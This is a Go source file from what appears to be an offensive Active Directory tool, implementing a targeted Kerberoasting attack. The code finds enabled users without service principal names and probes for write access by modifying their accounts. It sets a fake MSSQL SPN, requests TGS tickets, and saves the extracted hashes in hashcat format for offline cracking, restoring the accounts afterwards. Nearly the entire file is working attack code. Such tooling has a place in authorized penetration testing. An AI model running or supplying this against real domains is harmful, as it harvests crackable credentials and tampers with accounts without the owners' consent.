package kerberos

import (
	"fmt"
	"time"

	"github.com/go-ldap/ldap/v3"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/models"
)

// TargetedKerberoast performs targeted Kerberoasting attack
// Sets SPN on users we have write access to, Kerberoasts them, then restores
func TargetedKerberoast() error {
	output.PrintHeader("Targeted Kerberoast Attack")
	output.PrintInfo("Finding users with writable servicePrincipalName...")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	// Find all enabled user accounts without SPNs
	filter := "(&(objectCategory=person)(objectClass=user)(!servicePrincipalName=*)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))"
	attributes := []string{"distinguishedName", "sAMAccountName", "servicePrincipalName"}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil {
		return fmt.Errorf("failed to enumerate users: %w", err)
	}

	if len(result.Entries) == 0 {
		output.PrintWarning("No users without SPNs found")
		return nil
	}

	output.PrintSuccess("Found %d user(s) without SPNs", len(result.Entries))
	output.PrintInfo("Testing write access to servicePrincipalName attribute...\n")

	var writableUsers []ldap.Entry
	var tickets []models.KerberosTicket

	// Test each user for write access
	for _, entry := range result.Entries {
		samAccountName := entry.GetAttributeValue("sAMAccountName")
		dn := entry.DN

		// Skip privileged accounts
		if isPrivilegedAccount(samAccountName) {
			output.PrintVerbose("Skipping privileged account: %s", samAccountName)
			continue
		}

		// Test if we can write to this user's SPN
		if canWriteSPN(ctx, dn) {
			writableUsers = append(writableUsers, *entry)
			output.PrintSuccess("Writable: %s", samAccountName)
		} else {
			output.PrintVerbose("Not writable: %s", samAccountName)
		}
	}

	if len(writableUsers) == 0 {
		output.PrintWarning("\nNo users with writable servicePrincipalName found")
		output.PrintInfo("Note: You need GenericWrite, GenericAll, or WriteSPN permissions")
		return nil
	}

	output.PrintSuccess("\nFound %d writable user(s)!\n", len(writableUsers))

	// For each writable user, set SPN, Kerberoast, restore
	for i, entry := range writableUsers {
		samAccountName := entry.GetAttributeValue("sAMAccountName")
		dn := entry.DN
		originalSPNs := entry.GetAttributeValues("servicePrincipalName")

		output.PrintInfo("[%d/%d] Attacking: %s", i+1, len(writableUsers), samAccountName)

		// Set a temporary SPN
		tempSPN := fmt.Sprintf("MSSQLSvc/%s.%s:1433", samAccountName, ctx.Domain)
		output.PrintVerbose("Setting SPN: %s", tempSPN)

		if err := setSPN(ctx, dn, tempSPN); err != nil {
			output.PrintError("Failed to set SPN: %v", err)
			continue
		}

		output.PrintSuccess("SPN set successfully")

		// Wait a moment for AD replication
		time.Sleep(500 * time.Millisecond)

		// Request TGS ticket
		output.PrintInfo("Requesting TGS ticket...")
		ticket, err := requestTGS(ctx, tempSPN, samAccountName)
		if err != nil {
			output.PrintError("Failed to request TGS: %v", err)
		} else {
			output.PrintSuccess("TGS extracted!")
			tickets = append(tickets, *ticket)
		}

		// Restore original SPNs (or remove if there were none)
		output.PrintInfo("Restoring original state...")
		if err := restoreSPN(ctx, dn, originalSPNs); err != nil {
			output.PrintError("Failed to restore SPNs: %v", err)
			output.PrintWarning("Manual cleanup required: %s", dn)
		} else {
			output.PrintSuccess("Restored successfully")
		}

		fmt.Println()
	}

	if len(tickets) == 0 {
		output.PrintWarning("No TGS tickets were extracted")
		return nil
	}

	// Display results
	output.PrintHeader("Extracted TGS Hashes (Hashcat Format)")

	hashes := make([]string, 0, len(tickets))
	for _, ticket := range tickets {
		fmt.Println(ticket.Hash)
		hashes = append(hashes, ticket.Hash)
	}

	// Save to file
	filename := fmt.Sprintf("targeted_kerberoast_%s.txt", time.Now().Format("20060102_150405"))
	if err := output.SaveToFile(filename, hashes); err != nil {
		output.PrintError("Failed to save hashes: %v", err)
	}

	// Show cracking instructions
	showHashcatCommands(tickets)

	return nil
}

// setSPN sets a servicePrincipalName on a user
func setSPN(ctx *auth.Context, userDN string, spn string) error {
	modReq := ldap.NewModifyRequest(userDN, nil)
	modReq.Add("servicePrincipalName", []string{spn})

	return ctx.Conn.Modify(modReq)
}

// restoreSPN restores the original servicePrincipalName values
func restoreSPN(ctx *auth.Context, userDN string, originalSPNs []string) error {
	modReq := ldap.NewModifyRequest(userDN, nil)

	if len(originalSPNs) == 0 {
		// Remove all SPNs
		modReq.Replace("servicePrincipalName", []string{})
	} else {
		// Restore original SPNs
		modReq.Replace("servicePrincipalName", originalSPNs)
	}

	return ctx.Conn.Modify(modReq)
}

// canWriteSPN tests if we can write to a user's servicePrincipalName attribute
func canWriteSPN(ctx *auth.Context, userDN string) bool {
	// Try to set and immediately remove a test SPN
	testSPN := fmt.Sprintf("TEST/test-%d", time.Now().Unix())

	// Try to add the test SPN
	modReq := ldap.NewModifyRequest(userDN, nil)
	modReq.Add("servicePrincipalName", []string{testSPN})

	err := ctx.Conn.Modify(modReq)
	if err != nil {
		return false
	}

	// Immediately remove it
	modReq2 := ldap.NewModifyRequest(userDN, nil)
	modReq2.Delete("servicePrincipalName", []string{testSPN})
	ctx.Conn.Modify(modReq2) // Best effort cleanup

	return true
}

// isPrivilegedAccount checks if an account is privileged and should be skipped
func isPrivilegedAccount(samAccountName string) bool {
	privileged := []string{
		"Administrator",
		"krbtgt",
		"Guest",
		"DefaultAccount",
	}

	samLower := samAccountName
	for _, priv := range privileged {
		if samLower == priv {
			return true
		}
	}

	return false
}
